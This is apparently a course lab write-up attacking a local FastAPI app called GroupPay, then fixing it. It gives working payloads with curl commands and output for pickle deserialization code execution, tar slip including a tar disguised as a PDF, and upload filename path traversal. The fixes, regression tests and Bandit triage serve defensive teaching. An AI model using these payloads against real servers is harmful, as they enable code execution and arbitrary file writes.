# Lab 7: Deserialization and filesystem attacks

Three attacks on GroupPay, run locally against two versions:

- **Starter** (commit `4d3d126`) in a throwaway container: Python 3.9.6, FastAPI 0.128.8,
  uvicorn 0.39.0
- **Before the fix** (commit `10f8cdd`, after Tasks 5 and 6): Python 3.15.2

None of the requests needs a token.

| Attack | Starter, 3.9.6 | Before the fix, 3.15 | Fixed |
|---|---|---|---|
| 1. Pickle | **code executed** (200) | **code executed** (200) | 422, nothing executed |
| 2. Tar slip, normal tar | **file escaped** (200) | 422 | 422 |
| 2. Tar slip, tar disguised as PDF | **file escaped** (200) | reached `extractall`, only Python's filter stopped it (500) | 422 |
| 3. Filename traversal, text file | **file escaped** (200) | 422 | 422 |
| 3. Filename traversal, PNG header | **file escaped** (200) | **file escaped** (200) | 200, stored under a server-generated name |

How many `../` are needed depends on the server's working directory. The payloads below use
six, which is enough to reach `/` from the project directory.

## Attack 1: pickle runs code

**Target:** `POST /api/reports/import`, which called `pickle.loads(data)` on the request body.

```python
import pickle

class Proof:
    def __reduce__(self):
        # Writes the proof file, then returns the dictionary the handler expects
        code = "(open('/tmp/grouppay-lab7-proof', 'w').write('executed'), {'expenses': []})[1]"
        return (eval, (code,))

open("evil.pkl", "wb").write(pickle.dumps(Proof()))
```

```bash
curl -X POST localhost:8007/api/reports/import \
  -H "Content-Type: application/octet-stream" --data-binary @evil.pkl
```

```text
{"imported_rows":0}                 HTTP 200
$ cat /tmp/grouppay-lab7-proof
executed
```

`__reduce__` tells pickle which function to call to rebuild the object, and `pickle.loads`
calls it. The code runs during loading, so checking the result afterwards is too late. The
response is a normal 200, so nothing looks wrong from the outside.

**Fix:** the endpoint accepts only JSON that matches `ReportIn` in `app/models.py`. Parsing JSON
produces data and never calls functions. The body is limited to 1 MB (413) and 500 rows, and
every row is checked like `POST /expenses` (422). The import still only counts the rows.
Storing them and checking group membership is open (R-22, R-08).

## Attack 2: tar slip

**Target:** `POST /api/groups/{group_id}/receipt`, which unpacked `.tar` uploads with
`extractall`.

```python
import io, tarfile

with tarfile.open("evil.tar", "w") as tar:
    for name in ("%PDF-ok.txt", "../../../../../../tmp/grouppay-tarslip-proof"):
        info = tarfile.TarInfo(name)
        info.size = 7
        tar.addfile(info, io.BytesIO(b"escaped"))
```

```bash
curl -X POST localhost:8007/api/groups/1/receipt -F "file=@evil.tar;filename=receipt.tar"
```

```text
{"stored":"uploads/receipt.tar"}    HTTP 200 (Python 3.9.6)
$ cat /tmp/grouppay-tarslip-proof
escaped
```

Python 3.9.6 follows `../` in member names. Newer versions refuse, which on 3.15 gave
`OutsideDestinationError` and a 500.

The first member's name matters. A tar file starts with that name, so `%PDF-ok.txt` makes the
archive look like a PDF and passed our magic-byte check from Task 5. From there, only the Python
version prevented the escape.

**Policy: archives are rejected, and the extraction code is gone.** An image is one file that we
store without interpreting it. An archive is a set of instructions to create many files, so
unpacking it safely needs extra checks:

- member names: `../` and absolute paths
- symlinks, hard links and device files
- number of files and total unpacked size (a small archive can expand to gigabytes)
- the type of every file inside

A receipt is a single image or PDF, so users gain nothing from this. If archives are ever
needed: unpack into a new, empty directory with `filter="data"`, limit count and size, and check
every extracted file like a normal upload.

The upload check now also looks for the tar signature. Other disguises, such as a PDF with a zip
appended, would still be stored, but nothing in the app unpacks them.

## Attack 3: filename traversal

**Target:** the same endpoint, which stored files at `os.path.join(UPLOAD_DIR, file.filename)`.

```bash
printf '\x89PNG\r\n\x1a\ntrav-ok' > proof.png
curl -X POST localhost:8007/api/groups/1/receipt \
  -F "file=@proof.png;filename=../../../../../../tmp/grouppay-traversal-proof"
```

```text
{"stored":"uploads/../../../../../../tmp/grouppay-traversal-proof"}    HTTP 200
$ ls /tmp/grouppay-traversal-proof
/tmp/grouppay-traversal-proof
```

`os.path.join` does not clean the filename. `../` climbs out of `uploads/`, and an absolute
filename replaces `uploads/` completely. The Task 5 type check did not help, because the content
can start with a valid PNG header.

**Fix:** the server generates the name (a UUID) and takes the extension from the detected type.
The client's filename is not used at all, so there is nothing to sanitize. It also means uploads
cannot overwrite each other.

## Regression tests

| Attack | Test |
|---|---|
| 1. Pickle | `tests/test_report_import.py::test_pickle_rejected_and_not_executed` (all pickle protocols) |
| 2. Tar slip | `tests/test_receipts.py::test_archive_rejected_and_not_unpacked` (normal and disguised) |
| 3. Traversal | `tests/test_receipts.py::test_client_filename_never_used` |

The pickle, disguised tar and traversal tests failed on the old code. The normal tar cases already
passed there, because of the Task 5 type check.

## Bandit

```bash
bandit -r app/
```

Bandit 1.9.4 reported 8 findings before the fixes and 5 after.

| Finding | Location | Severity | Triage |
|---|---|---|---|
| B301 `pickle.loads` | `reporting.py` | Medium | **Fixed.** Real, proven by attack 1 |
| B403 `import pickle` | `reporting.py` | Low | **Fixed** together with B301 |
| B202 `extractall` | `expenses.py` | High | **Fixed.** Real, proven by attack 2 |
| B324 MD5 | `security.py:14` | High | **Real, open.** Unsalted MD5 for passwords is quick to crack. Argon2id follows in Task 10 (T-05, R-04). `usedforsecurity=False` would only hide it |
| B113 no timeout | `expenses.py:36` | Medium | **Real, open.** A hanging FX service blocks a worker (T-27, R-23) |
| B105 `JWT_SECRET` | `config.py:9` | Low | **Real, open, and worse than "Low".** Anyone who reads the repo can sign a token for any user. Tasks 10 and 13 (T-02) |
| B105 `DB_PASSWORD` | `config.py:4` | Low | **Real, open.** Not used yet, but it does not belong in git. Task 13 (T-30) |
| B105 `AWS_SECRET_ACCESS_KEY` | `config.py:19` | Low | **Open.** A placeholder for teaching, but the pattern is real. Task 13 (T-30) |

**What Bandit missed:** it never reported the filename traversal, and it skipped
`AWS_ACCESS_KEY_ID` and `RECEIPT_BACKUP_API_KEY`. A clean Bandit run does not mean the code is
secure.

**CI:** the `bandit` job prints the full report and then fails on any finding that is not in
`.bandit-baseline.json`. The baseline contains the 5 open findings above. A green job means
"nothing new", not "no findings". Whoever fixes a finding also removes it from the baseline:

```bash
bandit -r app -f json -o .bandit-baseline.json
```
